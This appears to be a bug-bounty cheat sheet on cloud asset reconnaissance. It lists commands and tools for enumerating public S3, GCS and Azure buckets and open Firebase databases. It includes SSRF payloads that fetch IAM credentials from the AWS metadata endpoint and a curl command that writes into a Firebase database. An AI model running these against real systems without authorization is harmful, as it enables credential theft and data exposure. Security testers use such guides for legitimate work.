# ☁️ Cloud Asset Recon

## Overview

Cloud platforms (AWS, GCP, Azure) expose services via predictable naming patterns. Finding misconfigured S3 buckets, exposed storage accounts, and unauthenticated cloud APIs is a highly rewarding area.

---

## AWS S3 Bucket Discovery

```bash
# Common naming patterns
target
target-dev
target-staging
target-prod
target-backup
target-assets
target-static
target-media
target-uploads
target-files
target-data
target-logs
target-images
target-documents

# Test with aws CLI (no auth needed for public buckets)
aws s3 ls s3://target-corp --no-sign-request
aws s3 ls s3://target-dev --no-sign-request

# S3Scanner
s3scanner scan --bucket target-corp
s3scanner scan --buckets-file targets.txt

# cloud_enum – multi-cloud bucket enum
python3 cloud_enum.py -k target.com -k targetcorp -k target

# lazys3
ruby lazys3.rb target

# GrayhatWarfare – search public S3 buckets
# https://buckets.grayhatwarfare.com/
```

---

## AWS Subdomain-Based Discovery

```bash
# S3 subdomains
target.s3.amazonaws.com
target.s3-us-east-1.amazonaws.com
target-backup.s3.eu-west-1.amazonaws.com

# Check via curl
curl -I https://target.s3.amazonaws.com/
# 403 = Exists but private
# 404 = Doesn't exist
# 200/ListBucket = Public!
```

---

## Google Cloud Storage

```bash
# Common GCS bucket patterns
target.storage.googleapis.com
target-com.storage.googleapis.com

# Check public access
curl https://storage.googleapis.com/storage/v1/b/TARGET_BUCKET/iam
curl "https://storage.googleapis.com/TARGET_BUCKET/?maxResults=100"

# GCPBucketBrute
python3 GCPBucketBrute.py -k target
```

---

## Azure Blob Storage

```bash
# Common Azure storage account patterns
target.blob.core.windows.net
targetprod.blob.core.windows.net
targetdev.blob.core.windows.net

# Check if container is publicly accessible
curl https://target.blob.core.windows.net/public?restype=container&comp=list

# MicroBurst – Azure recon
Import-Module MicroBurst.psm1
Invoke-EnumerateAzureBlobs -Base target
```

---

## AWS Metadata from SSRF

```bash
# If SSRF exists, use it to hit AWS metadata
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# Credentials obtained:
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "...",
  "Expiration": "..."
}

# Use credentials
aws configure
aws sts get-caller-identity
aws s3 ls
aws ec2 describe-instances
```

---

## Firebase Misconfiguration

```bash
# Check if Firebase DB is publicly accessible
curl https://target.firebaseio.com/.json
curl https://target-default-rtdb.firebaseio.com/.json

# If returns data = public read access!
# Try write access
curl -X PUT https://target.firebaseio.com/test.json -d '"hacked"'
```

---

## Cloud Recon Tools

```bash
# cloud_enum (multi-cloud)
pip install cloud-enum
cloud_enum -k target.com

# CloudBrute
cloudbrute -d target.com -k target -m aws,gcp,azure

# S3Scanner
pip install s3scanner
s3scanner scan --bucket target

# AWSBucketDump
python3 AWSBucketDump.py -D -l keywords.txt

# GrayhatWarfare (web)
# https://buckets.grayhatwarfare.com/?keywords=target
```

---

## Checklist

- [ ] Generate wordlist of company name + common suffixes
- [ ] Enumerate S3 buckets with cloud_enum or S3Scanner
- [ ] Check GCP and Azure storage with pattern guessing
- [ ] Check Firebase database (`.json` append)
- [ ] If SSRF exists, hit AWS metadata endpoint
- [ ] Search GrayhatWarfare for publicly indexed files
- [ ] Check for open Docker registries (ECR, GCR, ACR)
- [ ] Look for exposed Kubernetes dashboards

---

## References

- [cloud_enum](https://github.com/initstring/cloud_enum)
- [S3Scanner](https://github.com/sa7mon/S3Scanner)
- [GrayhatWarfare](https://buckets.grayhatwarfare.com/)
- [HackTricks - Cloud Pentesting](https://book.hacktricks.xyz/pentesting-cloud)
- [flaws.cloud](http://flaws.cloud/) – Practice AWS security challenges
